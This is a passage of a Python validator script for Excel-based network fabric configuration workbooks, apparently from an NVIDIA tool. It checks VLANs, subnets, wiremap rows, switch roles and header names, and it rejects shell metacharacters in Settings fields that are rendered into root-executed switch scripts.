#!/usr/bin/env python3
# SPDX-FileCopyrightText: Copyright (c) 2026 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
# SPDX-License-Identifier: MIT
"""
Validate an ERA Excel configuration file before import/generate.

Checks sheet structure, required fields, IP/subnet formats, VLAN integrity,
duplicate ports, and cross-sheet consistency. Reports all issues found
rather than stopping at the first error.

Usage:
    python3 scripts/validate_excel.py input/2-8-5-200/default/2-8-5-200.xlsx
    python3 scripts/validate_excel.py /path/to/any-config.xlsx
    make validate-excel EXCEL=input/2-8-5-200/default/2-8-5-200.xlsx
"""

import argparse
import ipaddress
import os
import re
import shutil
import sys
from collections import Counter, defaultdict
from datetime import datetime
from pathlib import Path

import openpyxl
from openpyxl.utils import get_column_letter

# Re-use the parser's canonical-role helpers so the validator and parser
# share one source of truth for category resolution.
from excel_parser import (OOB_TEMPLATE_VLAN, oob_access_vlan, gpu_routing_table_problems,
                          vlan_common_key, CANONICAL_ROLES, _classify_node_profile, canonical_category, oob_switch_svi_ips,
                          _VALID_AUTO_NEGOTIATE, _deploy_in_air, _parse_intake_nodes, _physical_host_macs,
                          collapsed_core_svi_ips,
                          _parse_cidr, plan_infra_addresses,
                          air_ext_storage_names, _build_wiremap_row_list,
                          build_wiremap_column_map, parse_air_settings,
                          resolve_oob_vlans, classify_host_role,
                          PLANE_LOOPBACK_BLOCKS,
                          gpu_index_errors, gpu_index_origin,
                          logical_gpu_plane, physical_gpu_plane,
                          _dataplane_host_ips, _svi_switch_ip, _svi_gateway_ip,
                          _wm_cell, oob_dhcp_client_count)
import asn_allocation as asn_alloc
from utils import (SWP_PORT_RE, canonical_swp_port, classify_net_profile, classify_node,
                   is_bside_sentinel, loopbacks_sheet_name)
from validate_host_bonds import validate_host_bonds_match_wire_map
from oob_reserved import (OOB_SUBNET, DEFAULT_AIR_MGMT_SUBNET,
                          AIR_MGMT_RESERVED_OWNERS, GATEWAY_OCTET,
                          ZTP_SERVER_OCTET, find_oob_collisions, air_mgmt_intruders,
                          oob_reserved_for_mode)
from infra_ip_allocation import InfraCapacityError, assert_inside, pool_size
from gpu_ip_allocation import (DUAL_PLANE_NICS_PER_NODE, GPU_HOST_START_OFFSET,
                               GpuCapacityError, GpuSubnetTooSmallError,
                               gpu_capacity, gpu_host_ips)
from _valid_archs import VALID_ARCHS

# The generator models live in the sibling `data-models/` tree in the internal
# monorepo (net-configurator/ is the public subtree). Add it to sys.path so the
# validator can consult the models. In the public distribution `data-models/` is
# absent, so the import below falls back to the standalone path.
_data_models_dir = Path(__file__).resolve().parents[2] / "data-models"
if _data_models_dir.is_dir():
    sys.path.insert(0, str(_data_models_dir))

try:
    from models import ModelError, load_arch_model
except ImportError:  # pragma: no cover - keeps standalone legacy paths working
    ModelError = ValueError
    load_arch_model = None

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# Per-arch enforcement mode for the canonical-role allow-list
# (docs/ROLES.md migration plan, step 3). When the Function / System Role
# cell holds a value that ISN'T in CANONICAL_ROLES:
#   strict -> error    (refuse to validate)
#   warn   -> warning  (legacy archs migrate at their own pace)
ROLE_ENFORCEMENT = {
    '2-4-3-200': 'warn',
    '2-4-5-800': 'strict',
    '2-8-5-200': 'warn',
    '2-8-9-400': 'warn',
    '2-8-5-400': 'strict',  # new arch (ERA-104), clean start
    '2-8-9-800': 'strict',
    '2-8-9-400-SP': 'strict',  # derived from 2-8-9-800 (clean start) → strict like its parent
    '2-2-3-400': 'strict',  # new arch (ERA-212), clean start
}

# Function values that are arch-specific. A canonical role may still be
# meaningless on a given arch — e.g. `csl` only exists in dual-plane
# (2-8-9-800); `ext-storage` only has CSL templates emitting BGP toward
# it. Validator errors when an operator picks an arch-incorrect role
# (silent misconfig otherwise — sessions stay Idle, role inert).
#
# Format: {function: {set of archs where this role IS valid}}
ARCH_RESTRICTED_FUNCTIONS = {
    'core':             frozenset({'2-4-3-200', '2-4-5-800', '2-8-5-200', '2-8-5-400', '2-8-9-400',
                                   '2-2-1-NA', '2-4-1-NA', '2-8-1-NA', '2-2-3-400'}),
    'csl':              frozenset({'2-4-5-800', '2-8-5-200', '2-8-5-400', '2-8-9-400', '2-8-9-800', '2-8-9-400-SP'}),
    'cs':               frozenset({'2-4-5-800', '2-8-5-200', '2-8-5-400', '2-8-9-400', '2-8-9-800', '2-8-9-400-SP'}),
    'gsl':              frozenset({'2-8-9-800', '2-8-9-400-SP'}),  # bare form, legacy
    'gsl-plane1':       frozenset({'2-4-5-800', '2-8-5-200', '2-8-5-400', '2-8-9-400', '2-8-9-800', '2-8-9-400-SP'}),
    'gsl-plane2':       frozenset({'2-4-5-800', '2-8-9-800'}),
    'gs-plane1':        frozenset({'2-4-5-800', '2-8-5-200', '2-8-5-400', '2-8-9-400', '2-8-9-800', '2-8-9-400-SP'}),
    'gs-plane2':        frozenset({'2-4-5-800', '2-8-9-800'}),
    'ext-storage':      frozenset({'2-8-9-800', '2-8-9-400-SP'}),
}

# 2-4-5-400 is a DEPOPULATED 2-8-5-200 (ERA-00004-001 v04): same chassis, same
# five adapters, half the GPUs, and — in the doc's own words — "the network
# pattern remains the same". So it peers with exactly the switch roles
# 2-8-5-200 peers with. Mirrored rather than hand-listed: five separate entries
# would be five chances to disagree, and the whole point is that they cannot.
ARCH_RESTRICTED_FUNCTIONS = {
    func: (archs | {'2-4-5-400'}) if '2-8-5-200' in archs else archs
    for func, archs in ARCH_RESTRICTED_FUNCTIONS.items()
}

# Categories that count as "switch" for mgmt-IP-required checks etc.
_SWITCH_CATEGORIES = frozenset({
    'core', 'csl', 'cs', 'cl', 'gsl', 'gsl-plane1', 'gsl-plane2',
    'gl-plane1', 'gl-plane2', 'gs-plane1', 'gs-plane2',
    'oob-switch', 'edge', 'air-oob',
})

# Devices whose mgmt IP is legitimately OUTSIDE every OOB VLAN subnet, and so
# are exempt from the reachability check in check_vlan_oob_mapping (ERA-61):
#
#   edge     — cust-net-edge-*, a customer-owned upstream device. Not ours to
#              address, and not on our OOB plane.
#   air-oob  — an Air virtual node; it belongs on air_mgmt_subnet, which has
#              its own overlap-vs-OOB check elsewhere in this file.
#
# Deliberately NOT _SWITCH_CATEGORIES. That set is shared by three unrelated
# call sites that want different membership, and reusing it here excluded every
# ERA-managed fabric switch — whose eth0 lands on the OOB plane and is exactly
# what the check exists to validate.
_OOB_SUBNET_EXEMPT_CATEGORIES = frozenset({'edge', 'air-oob'})

# Categories that satisfy the "have at least one compute/N-S leaf" check:
# core (converged collapsed), csl (dedicated 1-tier combined leaf+spine), or
# cl (dedicated 2-tier leaf). All three terminate the compute/N-S fabric.
_CONVERGED_LEAF_CATEGORIES = frozenset({'core', 'csl', 'cl'})

def is_intake_workbook(wb):
    """True for an intake-form workbook (ADR-0064).

    Delegates to `intake_to_legacy`, which owns the rule. This used to be a
    looser check of its own, which would have accepted a legacy workbook
    carrying a stray `Wiremap` tab and then failed further in.
    """
    import intake_to_legacy
    return intake_to_legacy.is_intake_workbook(wb)


def _add_intake_legacy_views(wb):
    """Add the legacy-shaped sheets, in memory, so the validators can run.

    Returns the `Origins` mapping each legacy row back to its intake cell.
    """
    import intake_to_legacy
    from excel_parser import _intake_air_block
    version_images, air_subnet = _intake_air_block(wb)
    origins = intake_to_legacy.Origins()
    intake_to_legacy.add_legacy_views(wb, version_images, air_subnet, origins)
    return origins


# Adapter columns the guide documents as optional; a sheet without one reads
# as all-blank, which is the column's documented default (e.g. ADR-0143: no
# `Port Disabled` column = all `No`, as in nc-v8 workbooks).
_OPTIONAL_INTAKE_HEADERS = {
    "Wiremap": {"port side (a)", "cable split (a)", "port side (z)",
                "cable split (z)", "port disabled"},
    "Network Data": {"use", "dhcp relay client"},
    "Switch Data": {"notes", "oob in"},
    "Host Data": {"notes"},
}


# A word-order rename (`Disable Port`, `Disabled Ports`) has one word from
# each set and no other words.
_PORT_WORDS = {"port", "ports"}
_DISABLED_WORDS = {"disable", "disabled"}


def _renamed_port_disabled(ws, row, template):
    """-> (header, cell) of a populated Wiremap column whose header looks like
    a renamed `Port Disabled` and whose values are all Yes/No, else None.

    The header, letters only, must be `disabled`, start with `portdisable`,
    be `port`/`disable(d)` in either order (`Disabled Port`) or be a close
    misspelling of `portdisabled`; `Disable LLDP` or `Disabled Reason` is
    another column. An empty column is not one.
    """
    import difflib
    import port_disabled
    for c in range(1, ws.max_column + 1):
        header = ws.cell(row, c).value
        if header is None or ' '.join(str(header).split()).lower() in template:
            continue
        key = re.sub(r'[^a-z]', '', str(header).lower())
        words = set(re.findall(r'[a-z]+', str(header).lower()))
        if not (key == 'disabled' or key.startswith('portdisable')
                or (words & _PORT_WORDS and words & _DISABLED_WORDS
                    and words <= _PORT_WORDS | _DISABLED_WORDS)
                or difflib.SequenceMatcher(
                    None, key, 'portdisabled').ratio() >= 0.8):
            continue
        values = [ws.cell(r, c).value for r in range(row + 1, ws.max_row + 1)]
        filled = [v for v in values if v is not None and str(v).strip()]
        if filled and all(port_disabled.parse_value(v) is not None
                          for v in filled):
            return str(header), ws.cell(row, c).coordinate
    return None


def validate_intake_headers(wb, result):
    """Every required intake column the legacy adapter reads must be present.

    `intake_to_legacy` copies a column only when it finds the header, so a
    renamed or deleted one silently blanks that data in every row. A missing
    optional column (`_OPTIONAL_INTAKE_HEADERS`) is a warning instead, so a
    workbook from before that column existed is still accepted -- except a
    missing `Port Disabled` whose Yes/No values sit under a renamed header.
    """
    import intake_to_legacy as itl
    wanted = {
        "Wiremap": itl._WIRE_MAP_FROM_INTAKE.values(),
        "Network Data": itl._VLAN_FROM_INTAKE.values(),
        "Switch Data": [*itl._NODES_FROM_SWITCH_DATA.values(),
                        *itl._LOOPBACK_FROM_SWITCH_DATA.values()],
        "Host Data": itl._NODES_FROM_HOST_DATA.values(),
    }
    for sheet, names in wanted.items():
        if sheet not in wb.sheetnames:
            continue
        ws = wb[sheet]
        try:
            row, cols = itl.header_row(ws), itl.column_map(ws)
        except ValueError:
            continue  # ambiguous header row: reported by the reader itself
        for name in dict.fromkeys(n for n in names if n):
            if name in cols:
                continue
            renamed = (sheet == "Wiremap" and name == "port disabled"
                       and _renamed_port_disabled(ws, row, set(names)))
            if renamed:
                result.error(sheet,
                             f"{sheet}: column '{renamed[0]}' ({renamed[1]}) "
                             f"looks like a renamed 'Port Disabled' column: "
                             f"it holds Yes/No values and no 'Port Disabled' "
                             f"header exists, so its Yes ports would be "
                             f"configured up. If this column is the Port "
                             f"Disabled column, rename it to 'Port Disabled'; "
                             f"otherwise rename this column.")
            elif name in _OPTIONAL_INTAKE_HEADERS.get(sheet, ()):
                result.warn(sheet,
                            f"{sheet}: optional column '{name}' is not in "
                            f"header row {row}, so every row reads it as "
                            f"blank. If it was renamed, restore the "
                            f"template header name.")
            else:
                result.error(sheet,
                             f"{sheet}: required column '{name}' is missing "
                             f"from header row {row} (renamed or deleted?). "
                             f"Its values would be read as blank on every "
                             f"row. Restore the template header name.")


def validate_intake_wiremap_rows(wb, result):
    """Wiremap rows that generate would silently drop are errors.

    - A cell merged down several data rows in a column the adapter reads
      keeps its value only in the top row; the other rows read blank and
      their cables are skipped.
    - A bare-number switch port (`49`) on a cabled row never matches the
      `swpN` names the switch config is built from, so that port and its
      peering vanish. Rows whose profile the parser reads as a number
      (Air -) are exempt, and so are rows it skips (Unused, Disabled) unless
      Display in Air is Yes, where the Air topology takes the port verbatim.
    - A blank Network Profile on a cabled switch row leaves the port out
      of the switch config.

    - A merge within one row that covers a read column other than its
      top-left cell blanks that column on a row with cable data.

    A row is cabled when both ends have a name and port, neither is `NA`,
    and neither name is a `SPARE` placeholder. Real external peers
    (`cust-net-edge-NN`, `ext-*`) are cabled.
    """
    import intake_reader as ir
    import intake_to_legacy as itl
    import port_disabled
    if 'Wiremap' not in wb.sheetnames or 'Switch Data' not in wb.sheetnames:
        return
    ws, sd = wb['Wiremap'], wb['Switch Data']
    try:
        hr, cols = ir.header_row(ws), ir.column_map(ws)
        sd_cols = ir.column_map(sd)
        sd_hr = ir.header_row(sd)
    except ValueError:
        return  # ambiguous header row: reported by the reader itself
    read_cols = {cols[k] for k in itl._WIRE_MAP_FROM_INTAKE.values() if k in cols}
    for rng in sorted(ws.merged_cells.ranges, key=lambda m: (m.min_row, m.min_col)):
        if (rng.max_row > max(hr, rng.min_row)
                and read_cols & set(range(rng.min_col, rng.max_col + 1))):
            result.error("Wiremap",
                         f"Wiremap!{rng.coord} is merged; only its first row "
                         f"keeps the value, so the other rows' cables are "
                         f"dropped. Unmerge it and repeat the value on every "
                         f"row.")
        elif rng.min_row == rng.max_row > hr:
            r = rng.min_row
            lost = sorted(read_cols & set(range(rng.min_col + 1, rng.max_col + 1)))
            if lost and any(ws.cell(r, c).value not in (None, '') for c in read_cols):
                names = ', '.join(f"'{ws.cell(hr, c).value}'" for c in lost)
                result.error("Wiremap",
                             f"Wiremap!{rng.coord} is merged across columns; "
                             f"only its first cell keeps a value, so {names} "
                             f"read blank on row {r} and that cable is dropped "
                             f"or changed. Unmerge it and fill each cell.")
    need = ('system name (a)', 'port (a)', 'system name (z)', 'port (z)')
    if not all(k in cols for k in need) or 'name' not in sd_cols:
        return  # without the endpoint columns no row can be checked
    switches = {str(sd.cell(r, sd_cols['name']).value).strip()
                for r in range(sd_hr + 1, sd.max_row + 1)
                if sd.cell(r, sd_cols['name']).value}

    def text(r, key):
        v = ws.cell(r, cols[key]).value if key in cols else None
        return '' if v is None else str(v).strip()

    for r in range(hr + 1, ws.max_row + 1):
        ends = [(side, text(r, f'system name ({side.lower()})'),
                 text(r, f'port ({side.lower()})')) for side in ('A', 'Z')]
        cabled = all(n and p and 'NA' not in (n.upper(), p.upper())
                     and not re.match(r'spare\b', n, re.IGNORECASE)
                     for _, n, p in ends)
        if not cabled:
            continue
        prof = text(r, 'network profile').lower()
        in_air = text(r, 'display in air').lower() == 'yes'
        numeric_ok = prof.startswith('air -') or (not in_air and any(
            k in prof for k in ('disabled', 'neighbor', 'unused', 'usused')))
        for side, name, port in ends:
            if (not numeric_ok and name in switches
                    and re.fullmatch(r'\d+(\.0)?', port)):
                num = port.split('.')[0]
                result.error("Wiremap",
                             f"Wiremap row {r}: Port ({side}) '{num}' on switch "
                             f"{name} is a bare number; write it as 'swp{num}'. "
                             f"Generate drops a port it cannot match.")
        if (any(n in switches for _, n, _ in ends)
                and not prof
                and port_disabled.parse_value(text(r, 'port disabled')) is False):
            (_, a, pa), (_, z, pz) = ends
            result.error("Wiremap",
                         f"Wiremap row {r}: Network Profile is blank on {a} {pa} -> "
                         f"{z} {pz}; generate leaves that port unconfigured. "
                         f"Set the profile, or 'Unused' for a spare cable.")


_NETWORK_DATA_SECTIONS = ('vrfs', 'port profiles', 'dhcp relay')


def validate_network_data_vlan_ids(wb, result):
    """Every row of the Network Data VLAN table needs a whole-number VLAN.

    The VLAN table is read top-down and stops at the first row without a
    usable VLAN, so a blank, decimal or non-numeric VLAN cell -- or a blank
    row inside the table -- silently drops every VLAN below it. Text-typed
    digits, booleans and the 1-4094 range are reported by `validate_vlans`.
    """
    from intake_reader import column_map, header_row
    if 'Network Data' not in wb.sheetnames:
        return
    ws = wb['Network Data']
    cols = column_map(ws)
    vlan_col = cols.get('vlan')
    if not vlan_col:
        return
    table_cols = sorted(set(cols.values()))
    first_blank = None
    for row in range(header_row(ws) + 1, ws.max_row + 1):
        first = ws.cell(row, 1).value
        if isinstance(first, str) and first.strip().lower() in _NETWORK_DATA_SECTIONS:
            break
        if isinstance(first, str) and first.strip().startswith('#'):
            continue
        values = [ws.cell(row, c).value for c in table_cols]
        if all(v is None or (isinstance(v, str) and not v.strip()) for v in values):
            first_blank = first_blank or row
            continue
        ref = _cell_ref('Network Data', row, vlan_col)
        if first_blank is not None:
            result.error("Network Data",
                         f"Row {row} has VLAN data below the blank row "
                         f"{first_blank}. The VLAN table ends at the first "
                         f"blank row, so this VLAN is never read. Remove the "
                         f"blank row.")
            first_blank = None
        vlan = ws.cell(row, vlan_col).value
        if vlan is None or (isinstance(vlan, str) and not vlan.strip()):
            result.error("Network Data",
                         f"{ref}: VLAN is blank. Enter a whole number "
                         f"between 1 and 4094; this VLAN and every VLAN "
                         f"below it would be dropped.")
        elif isinstance(vlan, float):
            result.error("Network Data",
                         f"{ref}: VLAN {vlan!r} is a decimal number. Enter "
                         f"a whole number between 1 and 4094.")
        elif isinstance(vlan, str):
            try:
                int(vlan.strip())
            except ValueError:
                result.error("Network Data",
                             f"{ref}: VLAN {vlan!r} is not a number. Enter "
                             f"a whole number between 1 and 4094; this VLAN "
                             f"and every VLAN below it would be dropped.")


REQUIRED_SHEETS = ["Settings", "Nodes", "VLANs & Profiles"]

REQUIRED_SETTINGS_KEYS = [
    "architecture",
    # bgp_asn is no longer required in Settings: per-node ASNs live
    # in the Loopbacks ASN column. A cross-check below requires an ASN *source*
    # (Settings.bgp_asn OR a populated Loopbacks ASN column).
    "loopback_base",
]

OPTIONAL_SETTINGS_KEYS = [
    # bgp_asn is optional: removed from shipped workbooks in favor of
    # the Loopbacks ASN column, but still recognized for older customer inputs.
    "bgp_asn",
    "mgmt_subnets",
    "management_switches",
    "site_name",
    "deploy_in_air",
    "tiers",
    "ns_tiers",
    "ew_tiers",
    "convergence",
    "disabled_ports",
    "ldap_enabled",
    "ldap_domain",
    "ldap_base_dn",
    "ldap_root_dn",
    "ldap_servers",
    "ldap_organization",
    "timezone",
    "mh_mac",
    # ADR-0125: global storage EVPN-MH toggle, Yes/No; missing or blank
    # keeps legacy EVPN-MH.
    "storage_multihoming_enabled",
    "anycast_mac",
    "ztp_server",
    "ntp_servers",
    "num_physical_ports",
    "status_page_enabled",
    "inference_only_enabled",
    "air_mgmt_subnet",
    "gpu_vlan_mode",
    "oob_uplink_mode",
    "gpu_planes",
    "ldap_organization",
    "pre_login_message",
    "post_login_message",
]

# R4-06: keys that are accepted by historical templates but have ZERO
# downstream consumers in the current pipeline. We warn rather than
# silently accept so operators don't think "I set X, it should work."
DEAD_SETTINGS_KEYS = {
    "exit_dhcp_servers": "no consumer in the current pipeline (was used by test scaffolding only); EXIT VRF DHCP is driven by the DHCP Relay table now",
    "telemetry_enabled": "no consumer in the current pipeline; switch telemetry is currently always-on via the per-arch `telemetry` block in inventory_defaults.yml",
    "netq_ip":           "no consumer in the current pipeline — there is no NetQ agent configuration anywhere in the tool",
    "ztp_enabled":       "no consumer in the current pipeline; ZTP is opt-in by which target you run (`make ztp-setup` / `make switch-ztp-deploy`), not by a Settings flag",
    "scalable_units":    "no consumer in the current pipeline; SU count is derived from the Nodes sheet (`su-<N>-node-<M>`)",
    "nodes_per_su":      "no consumer in the current pipeline; nodes-per-SU is derived from the Nodes sheet (`su-<N>-node-<M>`)",
    "air_username":      "Air credentials come from the .era-secrets vault (run `make air-setup`), not the Excel Settings sheet",
    "air_org":           "no consumer in the current pipeline",
}

# Node columns (1-based)
NODE_COL_FUNCTION = 1
NODE_COL_NAME = 2
NODE_COL_MAC = 3
NODE_COL_MGMT_IP = 4
NODE_COL_PREFIX = 5
NODE_COL_GATEWAY = 6

# NOTE: the Wire Map / Air_Only sheets are read by *header name*, not fixed
# column index — see the header-lookup helpers (tests/test_wiremap_header_lookup.py).
# A block of WM_COL_* / AIR_COL_* index constants used to live here describing a
# 13-column layout; the shipped sheets are a 10-column A/B layout
# ("System Name (A) | Port (A) | … | System Name (B) | Port (B) | … | Network Profile")
# and nothing referenced the constants. Removed rather than left to mislead.

MAC_RE = re.compile(r'^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$')
PORT_RE = re.compile(r'^(swp\d+([s]\d+)?|eth\d+|enp\d+s\d+f\d+(np\d+)?)$')
# The canonical switch-port grammar (SWP_PORT_RE) is imported at the top of
# this file from utils.py, where it is defined once so the validator and the
# topology generator cannot drift apart again (ERA-96).

# SEC (scan finding #1): Settings scalars that get rendered *unquoted* into a
# root-executed shell — NVUE config scripts (`nv set system ntp server X`,
# `... date-time timezone X`, `... aaa ldap base-dn X`) and the slapd debconf
# preseed. Each has a narrow legitimate charset (hostnames, IPs, LDAP DNs,
# timezone names); none need shell metacharacters. We reject those at the
# import gate so a hostile workbook can't inject commands, independent of any
# template-level quoting.
SHELL_INJECTION_PRONE_KEYS = (
    "ntp_servers",
    "timezone",
    "ldap_base_dn",
    "ldap_root_dn",
    "ldap_domain",
    "ldap_servers",
    # site_name is substituted into the {site} login-banner placeholder, which
    # is rendered into a root-executed switch config. Reject shell metacharacters
    # so a quote/`;`/`$` can't break out of the banner argument (security review #16).
    "site_name",
)
# Shell metacharacters + any ASCII control char. Deliberately allows the chars
# these structured fields legitimately use: alnum, space, . - _ / = , + : @
_SHELL_META_RE = re.compile(r"""[`$;|&<>(){}\[\]\\!*?~'"]|[\x00-\x1f\x7f]""")
_MAX_SETTINGS_SCALAR_LEN = 255


# Type column (optional, new in 2026-05-28 schema) — distinguishes switches
# from server/compute nodes for at-a-glance clarity on the Nodes tab. The
# Type column is OPTIONAL — older Excels without it still validate.
_VALID_TYPES = frozenset({'switch', 'node'})

# Function values that imply Type=switch (Cumulus VX). When the Type
# column is present, Function/Type consistency is enforced.
_SWITCH_FUNCTIONS = frozenset({
    'core', 'csl', 'gsl', 'gsl-plane1', 'gsl-plane2',
    'oob-switch', 'edge', 'air-oob',
})

# Function values that imply Type=node (Ubuntu / Cumulus host).
# Any numbered customer edge is a legitimate Air-only switch: the count is
# derived from the fabric's EXIT uplink load, not pinned, so the validator
# cannot carry a fixed list of names without failing every workbook that
# scales past the historical HA pair.
_CUST_NET_EDGE_RE = re.compile(r'^cust-net-edge-\d{2,}$')

_NODE_FUNCTIONS = frozenset({
    'gpu', 'support', 'storage', 'ext-storage',
    'dhcp', 'oob-server',
})

# Air-only documentary nodes (Enabled=Air state). These names ARE the
# auto-injected Air infrastructure; the operator's Nodes-tab row exists
# purely so they show up in the spreadsheet for awareness, not to drive
# provisioning. Validator enforces Name + Type consistency for these.
_KNOWN_AIR_NODES = {
    # L3 OOB mode (current default for all 4 archs). Only -01/-02 are listed
    # by name; the fabric fans its EXIT uplinks out over as many edges as the
    # scale needs (four at SU32 -- see cust_edge_count() in
    # generate_arch_excel.py), so the rest are matched by the pattern below.
    'cust-net-edge-01': 'switch',
    'cust-net-edge-02': 'switch',
    'external-conn':    'node',
    'external-dhcp':    'node',
    'utility':          'node',
    'ext-storage-01':   'node',
    'ext-storage-02':   'node',
    # L2 OOB mode (legacy — kept for operators who switch oob_uplink_mode)
    'dhcp-oob':         'node',
    'oob-server-01':    'node',
    'dhcp-edge':        'node',
    'air-oob-switch':   'switch',
}


# ---------------------------------------------------------------------------
# Result collector
# ---------------------------------------------------------------------------

# Finding label -> (legacy view sheet the check reads, intake sheet it came
# from). The validators read the in-memory legacy views (intake_to_legacy);
# the operator only has the intake form, so findings are re-labelled with the
# intake sheet and their row numbers mapped back to it.
_INTAKE_LABELS = {
    "VLANs & Profiles": ("VLANs & Profiles", "Network Data"),
    "Wire Map": ("Wire Map", "Wiremap"),
    "Settings": ("Settings", "Deployment"),
    "Air_Only": ("Air_Only", "Deployment"),
    "Loopbacks": ("Loopbacks & ASNs", "Switch Data"),
    "Nodes": ("Nodes", "Switch Data / Host Data"),
}

# Legacy sheet names quoted in message text -> the intake sheet.
_INTAKE_SHEET_TEXT = (
    ("VLANs & Profiles", "Network Data"),
    ("Loopbacks & ASNs", "Switch Data"),
    ("Wire Map", "Wiremap"),
    ("Nodes tab", "Switch Data / Host Data"),
)

# A finding that opens with a cell reference is on that reference's sheet.
_LEAD_REF = re.compile(r"^(?:'([^']+)'|([A-Za-z_]+))!")

# "Row 12", "rows 3 and 5", "on rows: [3, 5]", "VRFs section row 20".
_ROW_REF = re.compile(r"\b([Rr]ows?[ :\[(]{1,3})(\d+(?:(?:, ?| and )\d+)*)")


def _cell_ref(sheet, row, col):
    """Excel-style reference, e.g. `'Network Data'!D5` or `Wiremap!K12`."""
    quoted = sheet if sheet.isalnum() else f"'{sheet}'"
    if col is None:
        return f"{quoted}!{row}:{row}"
    return f"{quoted}!{get_column_letter(col)}{row}"


class ValidationResult:
    """Collects errors and warnings across all checks.

    `origins` (an `intake_to_legacy.Origins`) is set once the legacy views of
    an intake workbook are built. From then on every finding is labelled with
    the intake sheet and its row numbers are the intake rows.
    """

    def __init__(self):
        self.errors = []
        self.warnings = []
        # (system_name, port) of SU GPU/CPU Wire Map rows that are all
        # Display=No — what `apply_air_display_fix` flips to Yes when the
        # operator confirms the override. Empty unless that warning fired.
        self.air_display_fix_rows = []
        self.origins = None
        # The sheet each error was reported against, in `errors` order, so a
        # later check can tell which sheets already failed without reading text.
        self.error_sheets = []

    def at(self, legacy_sheet, row, col):
        """Reference to the cell a legacy-view cell was copied from."""
        origin = self.origins.cell(legacy_sheet, row, col) if self.origins else None
        if origin is None:
            return _cell_ref(legacy_sheet, row, col)
        return _cell_ref(*origin)

    def _locate(self, sheet, msg):
        if self.origins is None or sheet not in _INTAKE_LABELS:
            return sheet, msg
        legacy_sheet, label = _INTAKE_LABELS[sheet]
        found = set()

        def remap(match):
            parts = re.split(r"(, ?| and )", match.group(2))
            for i in range(0, len(parts), 2):
                origin = self.origins.row(legacy_sheet, int(parts[i]))
                if origin is not None:
                    found.add(origin[0])
                    parts[i] = str(origin[1])
            return match.group(1) + "".join(parts)

        msg = _ROW_REF.sub(remap, msg)
        for legacy, intake in _INTAKE_SHEET_TEXT:
            msg = msg.replace(legacy, intake)
        lead = _LEAD_REF.match(msg)
        if lead:
            found = {lead.group(1) or lead.group(2)}
        if len(found) == 1:
            label = found.pop()
        return label, msg

    def error(self, sheet, msg):
        self.error_sheets.append(sheet)
        sheet, msg = self._locate(sheet, msg)
        self.errors.append(f"[{sheet}] {msg}")

    def warn(self, sheet, msg):
        sheet, msg = self._locate(sheet, msg)
        self.warnings.append(f"[{sheet}] {msg}")

    @property
    def ok(self):
        return len(self.errors) == 0

    def summary(self):
        lines = []
        if self.errors:
            lines.append(f"\n{'='*60}")
            lines.append(f"ERRORS ({len(self.errors)})")
            lines.append(f"{'='*60}")
            for e in self.errors:
                lines.append(f"  ❌  {e}")
        if self.warnings:
            lines.append(f"\n{'='*60}")
            lines.append(f"WARNINGS ({len(self.warnings)})")
            lines.append(f"{'='*60}")
            for w in self.warnings:
                lines.append(f"  ⚠️  {w}")
        if self.ok and not self.warnings:
            lines.append("\n✅  All checks passed — Excel is valid.")
        elif self.ok:
            lines.append(f"\n✅  No errors found ({len(self.warnings)} warnings).")
        else:
            lines.append(f"\n❌  Validation failed: {len(self.errors)} error(s), {len(self.warnings)} warning(s).")
        return "\n".join(lines)


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _cell(ws, row, col):
    """Get cell value, stripping strings.

    `col=None` means "column not present in this sheet"; returns None
    rather than raising — lets optional-column code paths skip cleanly.
    """
    if col is None:
        return None
    v = ws.cell(row=row, column=col).value
    if isinstance(v, str):
        return v.strip()
    return v


def _parse_swp_port(value):
    match = SWP_PORT_RE.match(str(value or '').strip())
    if not match:
        return None
    parent = int(match.group(1))
    subport = int(match.group(2)) if match.group(2) is not None else None
    return parent, subport


def _endpoint_category(name, role_hint, nodes_function_map):
    name_str = str(name or '').strip()
    role_str = str(role_hint or '').strip()
    if name_str and nodes_function_map and name_str in nodes_function_map:
        return nodes_function_map[name_str]

    category = canonical_category(role_str, name_str or None)
    if category:
        return category

    lowered = name_str.lower()
    if lowered.startswith('cust-net-edge-'):
        return 'edge'
    if lowered.startswith('ext-'):
        return 'storage'
    return None


def _hardware_role_for_endpoint(function, peer_function, profile):
    profile_lc = str(profile or '').strip().lower()
    if not function or not profile_lc:
        return None

    if function == 'oob-switch':
        if profile_lc == 'oob':
            return 'oob_access'
        if profile_lc == 'oob uplink':
            return 'oob_uplink'
        return None

    if profile_lc == 'cpu/in-band network':
        return 'support' if peer_function == 'support' else 'cpu_inband'
    if profile_lc == 'gpu network':
        return 'gpu'
    if profile_lc == 'storage':
        return 'storage'
    if profile_lc == 'edge uplink':
        return 'common_exit'
    if profile_lc == 'oob uplink':
        return 'oob'
    if profile_lc in ('isl', 'n/s leaf peer'):
        return 'isl'
    return None


def validate_switch_hardware_ports(wb, settings, nodes_function_map, result):
    """Validate switch ports against public SN5600/SN2201 hardware limits."""
    if 'Wire Map' not in wb.sheetnames:
        return

    ws = wb['Wire Map']
    try:
        col_map = build_wiremap_column_map(ws, sheet_kind='wiremap')
    except ValueError:
        return

    columns = {
        'system_role': col_map.get('system_role'),
        'system_name': col_map.get('system_name'),
        'nic_port': col_map.get('nic_port'),
        'switch_role': col_map.get('switch_role'),
        'switch_name': col_map.get('switch_name'),
        'switch_port': col_map.get('switch_port'),
        'network_profile': col_map.get('network_profile'),
    }
    required = ('system_name', 'nic_port', 'switch_name', 'switch_port', 'network_profile')
    if any(columns.get(name) is None for name in required):
        return

    for row in range(2, ws.max_row + 1):
        profile = _cell(ws, row, columns['network_profile'])
        a_name = _cell(ws, row, columns['system_name'])
        a_role = _cell(ws, row, columns['system_role'])
        a_port = _cell(ws, row, columns['nic_port'])
        b_name = _cell(ws, row, columns['switch_name'])
        b_role = _cell(ws, row, columns['switch_role'])
        b_port = _cell(ws, row, columns['switch_port'])

        a_function = _endpoint_category(a_name, a_role, nodes_function_map)
        b_function = _endpoint_category(b_name, b_role, nodes_function_map)

        endpoints = (
            (a_name, a_port, columns['nic_port'], a_function, b_function),
            (b_name, b_port, columns['switch_port'], b_function, a_function),
        )
        for name, port, port_col, function, peer_function in endpoints:
            if not name or not port or function is None:
                continue
            role = _hardware_role_for_endpoint(function, peer_function, profile)
            parsed = _parse_swp_port(port)
            if role is None or parsed is None:
                continue

            port_str = str(port).strip()
